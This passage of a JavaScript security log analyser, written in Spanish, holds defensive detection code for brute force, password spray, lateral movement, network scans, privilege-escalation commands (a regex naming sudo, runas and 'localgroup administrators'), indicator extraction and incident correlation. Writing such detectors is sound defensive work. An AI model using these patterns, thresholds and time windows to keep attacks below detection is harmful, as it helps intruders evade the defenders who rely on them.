    user: g('user'), ip: g('ip'), host: g('host'), dest: g('dest'), dept: g('dept'), sheet: r._sheet || '',
    enc: g('enc'), file: g('file'), reg: g('reg'), share: g('share'), port: g('port'),
    bytes: (() => { const v = parseFloat(g('bytes').replace(/[^\d.-]/g, '')); return Number.isFinite(v) ? v : null; })(),
    eid, action, proc, logon, isFail, isOk, isLogon, ignored: false,
    detail: action || proc || eid
  };
}
const hostOf = (e) => (e && (e.dest || e.host)) || '';
function computeIgnored() {
  const A = {
    users: new Set((ALLOW.users || []).map(low)),
    ips: new Set((ALLOW.ips || []).map(low)),
    hosts: new Set((ALLOW.hosts || []).map(low))
  };
  EVT.forEach((e) => {
    e.ignored = !!((e.user && A.users.has(low(e.user))) || (e.ip && A.ips.has(low(e.ip))) || (e.host && A.hosts.has(low(e.host))) || (e.dest && A.hosts.has(low(e.dest))));
  });
}
const isPrivate = (ip) => /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.|169\.254\.|0\.|100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.)/.test(String(ip || ''));

/* ---------- detecciones ---------- */
function maxWindow(list, winMs) {
  let j = 0, best = 0, bi = 0;
  for (let i = 0; i < list.length; i++) {
    while (list[i].ts - list[j].ts > winMs) j++;
    if (i - j + 1 > best) { best = i - j + 1; bi = j; }
  }
  return { best, start: bi, end: bi + best - 1 };
}
function mkFinding(o, evs) {
  const byId = new Map();
  evs.forEach((e) => { if (e && !e.ignored) byId.set(e.id, e); });
  const all = [...byId.values()].sort((a, b) => a.ts - b.ts);
  const ids = all.map((e) => e.id);
  return {
    id: '', key: '', exito: false, accion: '', ...o,
    ids, evidence: all.slice(0, CFG.maxEvidencias), evidenceTotal: ids.length,
    users: uniq(all.map((e) => e.user).filter(Boolean)),
    ips: uniq(all.map((e) => e.ip).filter(Boolean)),
    hosts: uniq(all.map(hostOf).filter(Boolean)),
    t0: all.length ? all[0].ts : null,
    t1: all.length ? all[all.length - 1].ts : null
  };
}
function detectBrute(timed) {
  const out = [];
  const fails = timed.filter((e) => e.isFail && (e.ip || e.user));
  const groups = new Map();
  fails.forEach((e) => {
    const k = e.ip ? 'ip:' + e.ip : 'user:' + e.user;
    if (!groups.has(k)) groups.set(k, []);
    groups.get(k).push(e);
  });
  const winMs = CFG.ventanaFuerzaBruta * 60000;
  groups.forEach((g, k) => {
    const w = maxWindow(g, winMs);
    if (w.best < CFG.umbralFallos) return;
    const burst = g.slice(w.start, w.end + 1);
    const users = uniq(g.map((e) => e.user).filter(Boolean));
    const last = burst[burst.length - 1].ts;
    const isIp = k.startsWith('ip:');
    const val = k.slice(isIp ? 3 : 5);
    const succ = timed.filter((e) => e.isOk && e.isLogon && e.ts >= burst[0].ts && e.ts - last <= 30 * 60000 &&
      (isIp ? e.ip === val : users.includes(e.user)));
    // ATT&CK T1110.001 analytics 1522 and 1524 describe a success from the same source after failures.
    // Critical needs that: same IP. A burst grouped only by account has no source to match, so it is High.
    const sev = succ.length && isIp ? 'Crítico' : succ.length ? 'Alto' : w.best >= CFG.umbralFallosAlto ? 'Alto' : 'Medio';
    out.push(mkFinding({
      cat: 'Fuerza bruta', tactic: 'Credential Access', mitre: ['T1110'], exito: succ.length > 0, sev,
      title: isIp ? `Ráfaga de fallos desde ${val}` : `Ráfaga de fallos contra ${val}`,
      desc: `${g.length} intento(s) fallido(s) desde ${isIp ? 'la IP ' + val : 'la cuenta ' + val}; pico de ${w.best} en ${CFG.ventanaFuerzaBruta} min. Cuentas afectadas: ${users.join(', ') || 'no identificadas'}.`,
      justification: succ.length
        ? (isIp ? `Hay ${succ.length} inicio(s) exitoso(s) desde la misma IP dentro de los 30 min posteriores a la ráfaga: el acceso debe considerarse potencialmente comprometido.` : `Hay ${succ.length} inicio(s) exitoso(s) de las mismas cuentas dentro de los 30 min posteriores a la ráfaga, pero la ráfaga no tiene IP de origen para confirmar que es el mismo origen: revisar antes de dar por comprometido el acceso.`)
        : `Ráfaga de ${w.best} fallos sin inicio exitoso posterior en los registros. Puede ser un error de configuración, una contraseña vencida o un ataque no consumado.`,
      accion: succ.length ? 'Validar la sesión exitosa, revocar sesiones, forzar cambio de contraseña y revisar la actividad posterior.' : 'Bloquear o limitar el origen y verificar si es un usuario legítimo.'
    }, burst.concat(succ)));
  });
  return out.sort((a, b) => b.evidenceTotal - a.evidenceTotal).slice(0, 25);
}
function detectSpray(timed) {
  const out = [];
  const fails = timed.filter((e) => e.isFail && e.ip);
  const byIp = new Map();
  fails.forEach((e) => {
    if (!byIp.has(e.ip)) byIp.set(e.ip, new Map());
    const m = byIp.get(e.ip);
    m.set(e.user || '?', (m.get(e.user || '?') || 0) + 1);
  });
  byIp.forEach((users, ip) => {
    if (users.size < CFG.umbralCuentasIP) return;
    const maxPerUser = arrMax(users.values());
    if (maxPerUser >= CFG.umbralFallos) return; // ya cubierto por fuerza bruta
    const list = fails.filter((e) => e.ip === ip);
    if (list.length < CFG.umbralCuentasIP * 2) return;
    const first = list[0].ts;
    const succ = timed.filter((e) => e.isOk && e.isLogon && e.ip === ip && e.ts >= first && e.ts - first <= 6 * 36e5);
    out.push(mkFinding({
      cat: 'Fuerza bruta', tactic: 'Credential Access', mitre: ['T1110.003'], exito: succ.length > 0,
      sev: succ.length || (!isPrivate(ip) && users.size >= 3) ? 'Alto' : 'Medio',
      title: `Posible password spray desde ${ip}`,
      desc: `${list.length} fallos repartidos en ${users.size} cuentas desde la misma IP, con un máximo de ${maxPerUser} por cuenta: patrón compatible con pulverización de contraseñas.`,
      justification: 'Pocos intentos por cuenta evitan el bloqueo; muchas cuentas desde un mismo origen sugieren password spray. También puede ser un portal o aplicación mal configurada.',
      accion: 'Bloquear el origen, revisar si alguna cuenta tuvo éxito y aplicar MFA y bloqueo inteligente.'
    }, list.concat(succ)));
  });
  return out.sort((a, b) => b.evidenceTotal - a.evidenceTotal).slice(0, 12);
}
function detectLogins(timed) {
  const out = [];
  const ok = timed.filter((e) => e.isOk && e.isLogon && !e.aprox);
  const off = ok.filter((e) => { const h = e.ts.getHours(); return h < CFG.horaInicio || h >= CFG.horaFin; });
  const byUser = new Map();
  off.forEach((e) => { const u = e.user || 'sin usuario'; if (!byUser.has(u)) byUser.set(u, []); byUser.get(u).push(e); });
  [...byUser.entries()].sort((a, b) => b[1].length - a[1].length).slice(0, 8).forEach(([u, list]) => {
    const ips = uniq(list.map((e) => e.ip).filter(Boolean));
    const ext = ips.filter((ip) => !isPrivate(ip));
    out.push(mkFinding({
      cat: 'Inicio sospechoso', tactic: 'Initial Access', mitre: ['T1078'], sev: ext.length ? 'Alto' : 'Medio',
      title: `Inicios fuera de horario: ${u}`,
      desc: `${list.length} inicio(s) exitoso(s) fuera de ${CFG.horaInicio}:00–${CFG.horaFin}:00 (hora local). Orígenes: ${ips.slice(0, 6).join(', ') || 'no identificados'}${ext.length ? ' (incluye IP externa)' : ''}.`,
      justification: 'Horario fuera del rango configurado. Por sí solo no confirma un ataque: contrasta con la actividad del usuario, turnos y accesos remotos autorizados.',
      accion: 'Confirmar con el usuario o su gerente si el acceso fue legítimo; revisar la actividad de la sesión.'
    }, list));
  });
  const byIp = new Map();
  ok.forEach((e) => {
    if (!e.ip) return;
    if (!byIp.has(e.ip)) byIp.set(e.ip, new Set());
    byIp.get(e.ip).add(e.user || '?');
  });
  [...byIp.entries()].filter(([, s]) => s.size >= CFG.umbralCuentasIP).sort((a, b) => b[1].size - a[1].size).slice(0, 10).forEach(([ip, users]) => {
    out.push(mkFinding({
      cat: 'Inicio sospechoso', tactic: 'Initial Access', mitre: ['T1078'],
      sev: users.size >= CFG.umbralCuentasIP + 2 ? 'Alto' : 'Medio',
      title: `Origen ${ip} usado por ${users.size} cuentas`,
      desc: `Cuentas que iniciaron sesión desde ${ip}: ${[...users].join(', ')}.`,
      justification: 'Una IP que autentica varias cuentas distintas puede indicar credenciales reutilizadas o un equipo comprometido. También puede ser un servidor de salto, VPN o NAT legítimo.',
      accion: 'Identificar el equipo de origen y confirmar si es un servidor de salto autorizado.'
    }, ok.filter((e) => e.ip === ip)));
  });
  return out;
}
function detectEscalation(active) {
  const adminIds = new Set(['4720', '4724', '4728', '4732', '4756', '4726']);
  const re = /privileg|escalat|localgroup\s+administrators|add.*(member|grupo)|agreg\w*.*(grupo|member)|sudo|runas|elevat/i;
  const hits = active.filter((e) => adminIds.has(String(e.eid)) || re.test((e.proc || '') + ' ' + (e.action || '')));
  if (!hits.length) return [];
  const groups = new Map();
  hits.forEach((e) => {
    const k = JSON.stringify([e.user || 'sin usuario', e.host || 'sin equipo']);
    if (!groups.has(k)) groups.set(k, []);
    groups.get(k).push(e);
  });
  return [...groups.entries()].sort((a, b) => b[1].length - a[1].length).slice(0, 20).map(([k, list]) => {
    const [u, h] = JSON.parse(k);
    const strong = list.some((e) => ['4728', '4732', '4756'].includes(String(e.eid)) || /localgroup\s+administrators/i.test((e.proc || '') + ' ' + (e.action || '')));
    return mkFinding({
      cat: 'Escalamiento', tactic: 'Privilege Escalation', mitre: ['T1098'], sev: strong ? 'Alto' : 'Medio',
      title: `Cambios de privilegios: ${u}${h !== 'sin equipo' ? ' en ' + h : ''}`,
      desc: `${list.length} evento(s) de cuentas, grupos o privilegios. IDs: ${uniq(list.map((e) => e.eid).filter(Boolean)).join(', ') || 'sin ID'}.`,
      justification: 'Asignaciones de privilegios o cambios de membresía pueden ser escalamiento. Algunos eventos son normales (altas, soporte, administración); deben validarse uno por uno.',
      accion: 'Verificar cada cambio contra un ticket de cambio aprobado y revertir lo no justificado.'
    }, list);
  });
}
function detectCommands(active) {
  return PATRONES.map((p) => {
    const hits = active.filter((e) => p.re.test((e.proc || '') + ' ' + (e.action || '')));
    if (!hits.length) return null;
    const ext = hits.some((e) => e.ip && !isPrivate(e.ip));
    return mkFinding({
      cat: 'Comandos y procesos', tactic: p.tactic, mitre: p.mitre, sev: ext ? 'Alto' : p.sev, title: p.title,
      desc: `${hits.length} evento(s) coinciden con el patrón. ${p.why}`,
      justification: `La línea de comando coincide con un patrón asociado a ${p.title.toLowerCase()}. Es un indicador, no una confirmación: puede ser administración legítima.`,
      accion: p.accion
    }, hits);
  }).filter(Boolean);
}
function detectLateral(timed) {
  const out = [];
  const winMs = 60 * 60000;
  const net = timed.filter((e) => e.isOk && e.isLogon && e.user && hostOf(e) && (!e.logon || ['3', '10'].includes(String(e.logon))));
  const byUser = new Map();
  net.forEach((e) => { if (!byUser.has(e.user)) byUser.set(e.user, []); byUser.get(e.user).push(e); });
  byUser.forEach((g, u) => {
    if (g.length < CFG.umbralHosts) return;
    let j = 0, best = 0, bi = 0, bj = 0;
    const counts = new Map();
    for (let i = 0; i < g.length; i++) {
      const hi = hostOf(g[i]);
      if (!counts.has(hi)) counts.set(hi, 0);
      counts.set(hi, counts.get(hi) + 1);
      while (g[i].ts - g[j].ts > winMs) {
        const h = hostOf(g[j]);
        counts.set(h, counts.get(h) - 1);
        if (counts.get(h) <= 0) counts.delete(h);
        j++;
      }
      if (counts.size > best) { best = counts.size; bi = j; bj = i; }
    }
    if (best < CFG.umbralHosts) return;
    const winEvents = g.slice(bi, bj + 1);
    const hosts = new Set(winEvents.map(hostOf));
    const evs = winEvents.filter((e) => hosts.has(hostOf(e)));
    out.push(mkFinding({
      cat: 'Movimiento lateral', tactic: 'Lateral Movement', mitre: ['T1021'], sev: best >= CFG.umbralHostsAlto ? 'Alto' : 'Medio',
      title: `Usuario ${u} con sesiones en ${best} equipos en 1 hora`,
      desc: `Equipos: ${[...hosts].join(', ')}. ${evs.length} inicio(s) de sesión de red o RDP en la ventana.`,
      justification: 'Un mismo usuario con sesiones en varios equipos en poco tiempo puede indicar movimiento lateral, aunque también puede ser administración legítima o una cuenta de servicio.',
      accion: 'Validar si el usuario administra esos equipos; si no, revisar el origen de la primera sesión.'
    }, evs));
  });
  return out.sort((a, b) => b.evidenceTotal - a.evidenceTotal).slice(0, 15);
}
// Barrido o escaneo de red: una misma IP origen recibe bloqueos hacia muchos pares destino-puerto distintos en 5 min.
// Muchos destinos con el mismo puerto = barrido de red; muchos puertos en el mismo destino = escaneo de puertos.
// Desde fuera es reconocimiento (T1595); desde dentro, descubrimiento de red (T1046). Sin campo de puerto solo se cuentan destinos.
function detectEscaneo(timed) {
  const out = [];
  const bloqueos = timed.filter((e) => e.ip && e.dest && /deny|denied|block|bloque|drop|reject|rechaz|denega/i.test(e.action || ''));
  const grupos = new Map();
  bloqueos.forEach((e) => { if (!grupos.has(e.ip)) grupos.set(e.ip, []); grupos.get(e.ip).push(e); });
  const winMs = 5 * 60000, minPares = 5;
  const clave = (e) => e.dest + '|' + (e.port || '');
  grupos.forEach((g, ip) => {
    g.sort((a, b) => a.ts - b.ts);
    const cuenta = new Map(); let ini = 0, mejor = null;
    for (let j = 0; j < g.length; j++) {
      const k = clave(g[j]); cuenta.set(k, (cuenta.get(k) || 0) + 1);
      while (g[j].ts - g[ini].ts > winMs) { const ki = clave(g[ini]); cuenta.set(ki, cuenta.get(ki) - 1); if (!cuenta.get(ki)) cuenta.delete(ki); ini++; }
      if (cuenta.size >= minPares && (!mejor || cuenta.size > mejor.n)) mejor = { n: cuenta.size, ini, fin: j };
    }
    if (!mejor) return;
    const rafaga = g.slice(mejor.ini, mejor.fin + 1);
    const destinos = uniq(rafaga.map((e) => e.dest)).length;
    const puertos = uniq(rafaga.map((e) => e.port).filter(Boolean)).length;
    const escaneoPuertos = destinos === 1 && puertos >= minPares;
    const externo = !isPrivate(ip);
    const tipo = escaneoPuertos ? 'Escaneo de puertos' : 'Barrido de red';
    out.push(mkFinding({
      cat: 'Barrido de red', tactic: externo ? 'Reconnaissance' : 'Discovery', mitre: externo ? ['T1595'] : ['T1046'], sev: 'Medio',
      title: `${tipo} ${externo ? 'desde el exterior' : 'desde la red interna'}: ${ip}`,
      desc: `${ip} tuvo ${rafaga.length} bloqueo(s) hacia ${destinos} destino(s) y ${puertos || 'sin'} puerto(s) distinto(s) en 5 min.`,
      justification: externo
        ? 'Un origen externo que prueba muchos destinos o puertos es reconocimiento previo a un ataque. Es un indicador: puede ser un escáner autorizado.'
        : 'Un equipo interno que contacta muchos destinos o puertos bloqueados puede estar buscando servicios. Puede ser un escáner autorizado o software en el equipo.',
      accion: externo
        ? 'Confirmar si el origen es un escáner autorizado; si no lo es, bloquearlo y revisar si hubo conexiones permitidas desde esa IP.'
        : 'Identificar el equipo y el proceso que genera el tráfico; aislarlo si no es un escáner autorizado.'
    }, rafaga));
  });
  return out;
}
function detectAnomalies(timed) {
  const out = [];
  const valid = timed.filter((e) => !e.aprox);
  const perUserHour = new Map();
  valid.forEach((e) => {
    if (!e.user) return;
    const hk = ((e.ts.getFullYear() * 100 + e.ts.getMonth() + 1) * 100 + e.ts.getDate()) * 100 + e.ts.getHours();
    if (!perUserHour.has(e.user)) perUserHour.set(e.user, new Map());
    const m = perUserHour.get(e.user);
    if (!m.has(hk)) m.set(hk, []);
    m.get(hk).push(e);
  });
  const cands = [];
  perUserHour.forEach((hours, u) => {
    if (hours.size < 3) return;
    const counts = [...hours.values()].map((l) => l.length);
    const mean = counts.reduce((a, b) => a + b, 0) / counts.length;
    if (!mean) return;
    hours.forEach((list, hk) => {
      if (list.length >= CFG.minEventosAnomalia && list.length >= CFG.factorAnomalia * mean) {
        cands.push({ u, hk, hkLabel: fmt(list[0].ts).slice(0, 13), list, mean, ratio: list.length / mean });
      }
    });
  });
  cands.sort((a, b) => b.ratio * b.list.length - a.ratio * a.list.length).slice(0, 5).forEach((c) => {
    out.push(mkFinding({
      cat: 'Otras anomalías', tactic: 'Other', mitre: [], sev: 'Medio',
      title: `Volumen anómalo de eventos: ${c.u}`,
      desc: `${c.list.length} eventos en la hora ${c.hkLabel}:00, frente a un promedio de ${c.mean.toFixed(1)} por hora (${c.ratio.toFixed(1)}×).`,
      justification: `El volumen supera ${CFG.factorAnomalia} veces el promedio de la cuenta. Puede deberse a un proceso automatizado legítimo.`,
      accion: 'Revisar qué acciones se realizaron en esa hora y si corresponden a un proceso programado.'
    }, c.list));
  });
  const cntIP = new Map();
  valid.forEach((e) => { if (e.ip) cntIP.set(e.ip, (cntIP.get(e.ip) || 0) + 1); });
  const vals = [...cntIP.values()];
  const mIP = vals.length ? vals.reduce((a, b) => a + b, 0) / vals.length : 0;
  [...cntIP.entries()].filter(([, n]) => n >= CFG.minEventosIP && n >= CFG.factorIP * mIP)
    .sort((a, b) => b[1] - a[1]).slice(0, 3).forEach(([ip, n]) => {
      out.push(mkFinding({
        cat: 'Otras anomalías', tactic: 'Other', mitre: [], sev: 'Medio',
        title: `IP con actividad repetida: ${ip}`,
        desc: `${n} eventos desde ${ip}, frente a un promedio de ${mIP.toFixed(1)} por IP.`,
        justification: `La frecuencia supera ${CFG.factorIP} veces el promedio entre IP. Puede ser un escáner, un servicio legítimo o un equipo comprometido.`,
        accion: 'Identificar el propietario de la IP y revisar los tipos de evento que genera.'
      }, valid.filter((e) => e.ip === ip)));
    });
  const off = new Map();
  valid.forEach((e) => {
    const h = e.ts.getHours();
    if (h >= CFG.horaInicio && h < CFG.horaFin) return;
    const hk = ((e.ts.getFullYear() * 100 + e.ts.getMonth() + 1) * 100 + e.ts.getDate()) * 100 + e.ts.getHours();
    if (!off.has(hk)) off.set(hk, []);
    off.get(hk).push(e);
  });
  const hourly = new Map();
  valid.forEach((e) => { const hk = ((e.ts.getFullYear() * 100 + e.ts.getMonth() + 1) * 100 + e.ts.getDate()) * 100 + e.ts.getHours(); hourly.set(hk, (hourly.get(hk) || 0) + 1); });
  const mH = hourly.size ? [...hourly.values()].reduce((a, b) => a + b, 0) / hourly.size : 0;
  const peaks = [...off.entries()].filter(([, l]) => l.length >= CFG.minEventosAnomalia && l.length >= CFG.factorAnomalia * mH)
    .sort((a, b) => b[1].length - a[1].length).slice(0, 5);
  if (peaks.length) {
    const all = peaks.flatMap(([, l]) => l);
    out.push(mkFinding({
      cat: 'Otras anomalías', tactic: 'Other', mitre: [], sev: 'Medio', standalone: true,
      title: `Picos de actividad fuera de horario (${peaks.length} hora${peaks.length === 1 ? '' : 's'})`,
      desc: peaks.map(([, l]) => `${fmt(l[0].ts).slice(0, 13)}:00 → ${l.length} eventos`).join(' · ') + `. Promedio general: ${mH.toFixed(1)} eventos por hora.`,
      justification: 'Actividad concentrada fuera del horario laboral. Puede ser mantenimiento, respaldos programados o un incidente.',
      accion: 'Revisar qué cuentas y equipos participaron y si había una ventana de mantenimiento aprobada.'
    }, all));
  }
  return out;
}
/* Contexto de activos: sube un nivel la criticidad si el hallazgo involucra un equipo crítico o una cuenta privilegiada. Nunca la baja. */
function enriquecerActivos(list) {
  const hosts = new Set(ACTIVOS.hosts.map(low)), users = new Set(ACTIVOS.users.map(low));
  if (!hosts.size && !users.size) return list;
  const subir = { 'Bajo': 'Medio', 'Medio': 'Alto', 'Alto': 'Crítico', 'Crítico': 'Crítico' };
  return list.map((f) => {
    const ctx = [];
    if ((f.hosts || []).some((h) => hosts.has(low(h)))) ctx.push('Equipo crítico');
    if ((f.users || []).some((u) => users.has(low(u)) || users.has(low(String(u).split('\\').pop())))) ctx.push('Cuenta privilegiada');
    if (!ctx.length) return f;
    return { ...f, sev: subir[f.sev] || f.sev, contexto: ctx };
  });
}
function finalizeFindings(list) {
  const used = new Set();
  const out = [];
  list.filter((f) => f && f.evidenceTotal > 0).forEach((f) => {
    const base = f.cat + '::' + f.title;
    let key = base, n = 2;
    while (used.has(key)) { key = base + '::' + n++; }
    used.add(key);
    out.push({ ...f, key });
  });
  out.sort((a, b) => SEV[b.sev] - SEV[a.sev] || b.evidenceTotal - a.evidenceTotal);
  return out.map((f, i) => ({ ...f, id: 'H-' + p2(i + 1), confianza: confianzaDe(f), explicacion: explicacionSimple(f), regla: window.SOCOP.reglaParaHallazgo(f, COBERTURA_REGLAS) }));
}
function buildFlags() {
  FLAG = Object.create(null);
  FINDINGS.forEach((f) => {
    f.ids.forEach((id) => {
      const x = FLAG[id] || (FLAG[id] = { sev: 'Bajo', cats: new Set(), findings: [] });
      if (SEV[f.sev] > SEV[x.sev]) x.sev = f.sev;
      x.cats.add(f.cat);
      if (!x.findings.includes(f.id)) x.findings.push(f.id);
    });
  });
}
function buildRisk() {
  RISK = Object.create(null);
  FINDINGS.forEach((f) => {
    [...f.users.map((v) => 'Usuario:' + v), ...f.ips.map((v) => 'IP:' + v), ...f.hosts.map((v) => 'Equipo:' + v)].forEach((k) => {
      if (!RISK[k]) RISK[k] = { score: 0, n: 0, events: 0 };
      RISK[k].score += W[f.sev];
      RISK[k].n++;
    });
  });
  EVT.filter((e) => FLAG[e.id]).forEach((e) => {
    if (e.user && RISK['Usuario:' + e.user]) RISK['Usuario:' + e.user].events++;
    if (e.ip && RISK['IP:' + e.ip]) RISK['IP:' + e.ip].events++;
    const hd = hostOf(e);
    if (hd && RISK['Equipo:' + hd]) RISK['Equipo:' + hd].events++;
  });
}
function uniqCI(a) {
  const seen = new Set(); const out = [];
  a.forEach((v) => { const k = low(v).trim(); if (k && !seen.has(k)) { seen.add(k); out.push(String(v).trim()); } });
  return out;
}
function buildIOC() {
  const flagged = EVT.filter((e) => FLAG[e.id]);
  const text = flagged.map((e) => `${e.proc} ${e.action} ${e.detail}`).join('\n');
  const urls = uniqCI((text.match(/https?:\/\/[^\s'"<>]+/gi) || []).map((u) => u.replace(/[),.;]+$/, '')));
  const domains = uniqCI((text.match(/\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|io|ru|cn|xyz|top|info|co|es|mx|local|online|site|club|shop|cloud|app|dev|me|biz|tk|ml|ga|cf|gq|work|support|live)\b/gi) || []).map((d) => d.toLowerCase()));
  const hashes = uniqCI(text.match(/\b[a-f0-9]{64}\b|\b[a-f0-9]{40}\b|\b[a-f0-9]{32}\b/gi) || []);
  const ips = uniqCI(flagged.map((e) => e.ip).filter(Boolean).concat(text.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []));
  const ioc = {
    IP: ips, Usuario: uniqCI(flagged.map((e) => e.user).filter(Boolean)), Equipo: uniqCI(flagged.map(hostOf).filter(Boolean)),
    URL: urls, Dominio: domains, Hash: hashes
  };
  const counts = {};
  Object.keys(ioc).forEach((k) => { counts[k] = new Map(); ioc[k].forEach((v) => counts[k].set(low(v), 0)); });
  flagged.forEach((e) => {
    if (e.ip && counts.IP.has(low(e.ip))) counts.IP.set(low(e.ip), counts.IP.get(low(e.ip)) + 1);
    if (e.user && counts.Usuario.has(low(e.user))) counts.Usuario.set(low(e.user), counts.Usuario.get(low(e.user)) + 1);
    const hd = hostOf(e);
    if (hd && counts.Equipo.has(low(hd))) counts.Equipo.set(low(hd), counts.Equipo.get(low(hd)) + 1);
  });
  ['URL', 'Dominio', 'Hash'].forEach((k) => {
    const re = k === 'URL' ? /https?:\/\/[^\s'"<>]+/gi : k === 'Hash' ? /\b[a-f0-9]{64}\b|\b[a-f0-9]{40}\b|\b[a-f0-9]{32}\b/gi : /\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|io|ru|cn|xyz|top|info|co|es|mx|local|online|site|club|shop|cloud|app|dev|me|biz|tk|ml|ga|cf|gq|work|support|live)\b/gi;
    (text.match(re) || []).forEach((v) => { const key = low(v.replace(/[),.;]+$/, '')); if (counts[k].has(key)) counts[k].set(key, counts[k].get(key) + 1); });
  });
  IOC_COUNTS = counts;
  return ioc;
}
function riskScore(inc) {
  const c = { 'Crítico': 0, 'Alto': 0, 'Medio': 0, 'Bajo': 0 };
  inc.findings.forEach((f) => c[f.sev]++);
  let score = c['Crítico'] * 18 + c['Alto'] * 10 + c['Medio'] * 4 + c['Bajo'] * 1;
  if (inc.hasSuccess) score += 15;
  if (inc.ips.some((ip) => !isPrivate(ip))) score += 10;
  if (inc.hosts.some((h) => /^(SRV|DC|DB|FS|WEB|SQL)/i.test(h))) score += 8;
  if (inc.findings.some((f) => f.tactic === 'Impact')) score += 15;
  if (inc.findings.some((f) => f.standalone)) score -= 8; // los picos agregados son contexto, no una cadena de ataque
  const floor = { 'Crítico': 80, 'Alto': 55, 'Medio': 30, 'Bajo': 10 }[inc.sev] || 0;
  return clamp(Math.round(Math.max(score, floor)), 0, 100);
}
function buildIncidents() {
  const F = FINDINGS, n = F.length;
  if (!n) return [];
  const parent = F.map((_, i) => i);
  const find = (i) => { while (parent[i] !== i) { parent[i] = parent[parent[i]]; i = parent[i]; } return i; };
  const union = (a, b) => { const ra = find(a), rb = find(b); if (ra !== rb) parent[ra] = rb; };
  const info = F.map((f) => {
    let t0 = Infinity, t1 = -Infinity;
    f.ids.forEach((id) => { const e = EVT[id]; if (e) { t0 = Math.min(t0, +e.ts); t1 = Math.max(t1, +e.ts); } });
    return { t0, t1, ents: new Set([...f.users.map((v) => 'U:' + v), ...f.ips.map((v) => 'I:' + v), ...f.hosts.map((v) => 'H:' + v)]) };
  });
  const buckets = new Map();
  F.forEach((f, i) => {
    [...f.users.map((v) => 'U:' + v), ...f.ips.map((v) => 'I:' + v), ...f.hosts.map((v) => 'H:' + v)].forEach((k) => {
      if (!buckets.has(k)) buckets.set(k, []);
      buckets.get(k).push(i);
    });
  });
  const GAP = CFG.ventanaCorrelacion * 60000;
  buckets.forEach((list) => {
    for (let a = 0; a < list.length; a++) {
      for (let b = a + 1; b < list.length; b++) {
        const i = list[a], j = list[b];
        if (find(i) === find(j)) continue;
        if (F[i].standalone || F[j].standalone) continue;
        const shared = [...info[i].ents].filter((k) => info[j].ents.has(k));
        if (!shared.length) continue;
        const gap = Math.max(0, Math.max(info[i].t0, info[j].t0) - Math.min(info[i].t1, info[j].t1));
        if (gap > GAP) continue;
        const hasU = shared.some((k) => k.startsWith('U:'));
        const hasH = shared.some((k) => k.startsWith('H:'));
        const hasI = shared.some((k) => k.startsWith('I:'));
        // Evita fusionar todo por un único servidor compartido: se exige
        // más de una entidad, o una relación fuerte cuenta+equipo / IP+entidad.
        if (shared.length >= 2 || (hasU && hasH) || (hasI && (hasU || hasH))) union(i, j);
      }
    }
  });
  const groups = new Map();
  F.forEach((f, i) => { const r = find(i); if (!groups.has(r)) groups.set(r, []); groups.get(r).push(f); });
  return [...groups.values()].map((fs) => {
    fs = fs.slice().sort((a, b) => SEV[b.sev] - SEV[a.sev]);
    const ids = uniq(fs.flatMap((f) => f.ids));
    const eventCount = ids.length;
    const all = ids.map((id) => EVT[id]).filter(Boolean).sort((a, b) => a.ts - b.ts);
    const events = all.slice(0, 2500);
    const sev = fs.reduce((m, f) => SEV[f.sev] > SEV[m] ? f.sev : m, 'Bajo');
    // Primer instante por táctica en un solo recorrido (antes: búsqueda cuadrática por táctica).
    const idsDeInc = new Set(ids), primero = new Map();
    fs.forEach((f) => { if (!f.tactic) return; f.ids.forEach((id) => { if (!idsDeInc.has(id)) return; const e = EVT[id]; if (!e) return; const t = +e.ts; const cur = primero.get(f.tactic); if (cur === undefined || t < cur) primero.set(f.tactic, t); }); });
    const chain = TACTICAS.filter((t) => primero.has(t)).map((t) => ({ t, at: primero.get(t) })).sort((a, b) => a.at - b.at).map((x) => x.t);
    const users = uniq(fs.flatMap((f) => f.users));
    const ips = uniq(fs.flatMap((f) => f.ips));
    const hosts = uniq(fs.flatMap((f) => f.hosts));
    const hasSuccess = fs.some((f) => f.exito);
    const inc = {
      key: fnv(fs.map((f) => f.key).sort().join('|')), title: fs[0].title, findings: fs,
      ids, events, eventCount, sev, users, ips, hosts, tactics: chain, hasSuccess,
      t0: all.length ? all[0].ts : null, t1: all.length ? all[all.length - 1].ts : null
    };
    inc.risk = riskScore(inc);
    return inc;
  }).sort((a, b) => SEV[b.sev] - SEV[a.sev] || b.risk - a.risk || ((a.t0 ? +a.t0 : 0) - (b.t0 ? +b.t0 : 0)))
    .map((inc, i) => ({ ...inc, id: 'INC-' + p2(i + 1) }));
}
function estadoFinding(key) { return (TRI[key] && TRI[key].estado) || 'Nuevo'; }
function estadoInc(inc) {
  return inc.findings.some((f) => !CERRADOS.includes(estadoFinding(f.key))) ? 'Abierto' : 'Cerrado';
}
function pbSteps(inc) {
  const cats = uniq(inc.findings.map((f) => f.cat));
  return uniq(cats.flatMap((c) => PLAYBOOK[c] || []).concat(['Preservar los logs originales como evidencia']));
}
function pbPendientes() {
  return INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').reduce((acc, i) => {
    const done = PB[i.key] || {};
    return acc + pbSteps(i).filter((s) => !done[fnv(s)]).length;
  }, 0);
}
function accionesRealizadas(inc) {
  if (isUiEn()) return accionesRealizadasEn(inc);
  const st = inc.findings.map((f) => estadoFinding(f.key));
  const cnt = (s) => st.filter((x) => x === s).length;
  const partes = [`Triage: ${cnt('Nuevo')} nuevo(s), ${cnt('En investigación')} en investigación, ${cnt('Confirmado')} confirmado(s), ${cnt('Falso positivo')} falso(s) positivo(s), ${cnt('Cerrado')} cerrado(s).`];
  const steps = pbSteps(inc);
  const done = PB[inc.key] || {};
  const hechos = steps.filter((s) => done[fnv(s)]).length;
  partes.push(`Playbook: ${hechos} de ${steps.length} pasos marcados como completados.`);
  const notas = inc.findings.map((f) => (TRI[f.key] || {}).nota).filter(Boolean);
  if (notas.length) partes.push('Notas del analista: ' + notas.join(' | '));
  const cont = CONT[inc.key] || [];
  if (cont.length) partes.push('Contención registrada: ' + cont.map((c) => `${c.accion} en ${c.objetivo} (${fmt(new Date(c.t))}${c.por ? ', ' + c.por : ''})`).join('; ') + '.');
  return partes.join(' ');
}

/* ---------- análisis principal ---------- */
async function analyze({ goDash = false } = {}) {
  if (!RAW.length || analyzing) return;
  analyzing = true;
  const t0 = performance.now();
  iaResumen = null; iaUsada = false;
